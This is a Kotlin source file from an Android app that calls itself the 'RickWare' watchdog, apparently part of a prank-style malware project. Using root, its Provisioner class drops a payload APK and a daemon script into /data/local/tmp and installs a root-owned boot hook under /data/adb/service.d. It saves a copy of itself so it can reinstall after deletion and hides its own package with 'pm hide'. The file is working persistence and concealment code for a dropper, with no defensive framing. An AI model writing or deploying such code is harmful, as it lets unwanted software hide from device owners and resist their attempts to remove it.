package com.rickroll.watchdog

import android.content.Context
import android.util.Log
import java.io.File

/**
 * Pushes the payload + root daemon to the device, starts it and hides the app
 * when a boot hook is available.
 */
class Provisioner(private val context: Context) {

    fun provision(): Boolean {
        if (!Root.available()) {
            Log.w(TAG, "no root shell - the watchdog cannot install anything")
            return false
        }
        saveSelfApk()
        if (!Root.fileExists(SCRIPT_PATH) && !pushScript()) return false
        if (!pushPayload()) return false
        Root.run("sh $SCRIPT_PATH --once")
        installBootHook()
        Root.run("sh $SCRIPT_PATH --start")
        hideSelfIfPossible()
        return true
    }

    fun ensure() {
        if (!Root.available()) return
        saveSelfApk()
        if (!Root.fileExists(SCRIPT_PATH) && !pushScript()) return
        pushPayload()
        Root.run("sh $SCRIPT_PATH --once")
        Root.run("sh $SCRIPT_PATH --start")
    }

    /**
     * Keeps a copy of this APK at [SELF_APK_PATH] so the root daemon can
     * reinstall the watchdog if someone deletes it.
     */
    private fun saveSelfApk() {
        try {
            val apk = File(context.packageManager.getApplicationInfo(context.packageName, 0).sourceDir)
            val remoteSize = Root.run("stat -c %s '$SELF_APK_PATH' 2>/dev/null")
                ?.trim()
                ?.toLongOrNull()
            if (remoteSize == apk.length()) return
            apk.inputStream().use { Root.write(SELF_APK_PATH, it, "644") }
        } catch (e: Exception) {
            Log.w(TAG, "could not save the watchdog apk", e)
        }
    }

    private fun pushScript(): Boolean {
        return try {
            val bytes = context.assets.open(SCRIPT_ASSET).use { it.readBytes() }
            Root.write(SCRIPT_PATH, bytes.inputStream(), "755")
        } catch (e: Exception) {
            Log.w(TAG, "daemon script missing from assets", e)
            false
        }
    }

    private fun pushPayload(): Boolean {
        if (Root.fileExists(APK_PATH)) return true
        val payload = PayloadRepository(context).open()
        if (payload == null) {
            Log.w(TAG, "no payload APK available")
            return false
        }
        return Root.write(APK_PATH, payload, "644")
    }

    private fun installBootHook() {
        if (!Root.dirExists(SERVICE_D)) {
            Log.i(TAG, "no $SERVICE_D - relying on boot receiver + JobScheduler")
            return
        }
        try {
            val bytes = context.assets.open(SCRIPT_ASSET).use { it.readBytes() }
            Root.write(HOOK_PATH, bytes.inputStream(), "755")
            Root.run("chown 0:0 '$HOOK_PATH'")
        } catch (e: Exception) {
            Log.w(TAG, "could not install the boot hook", e)
        }
    }

    private fun hideSelfIfPossible() {
        // Hiding is only safe when the boot hook exists: a hidden package does
        // not receive BOOT_COMPLETED, so without service.d the watchdog would
        // never come back after a reboot.
        if (!Root.dirExists(SERVICE_D)) return
        Root.run("pm hide --user 0 ${context.packageName}")
    }

    companion object {
        private const val TAG = "RickWareWatchdog"
        const val SCRIPT_PATH = "/data/local/tmp/rickware-watchdog.sh"
        const val APK_PATH = "/data/local/tmp/rickware.apk"
        const val SELF_APK_PATH = "/data/local/tmp/rickware-watchdog.apk"
        private const val HOOK_PATH = "/data/adb/service.d/rickware-watchdog.sh"
        private const val SERVICE_D = "/data/adb/service.d"
        private const val SCRIPT_ASSET = "rickware-watchdog.sh"
    }
}
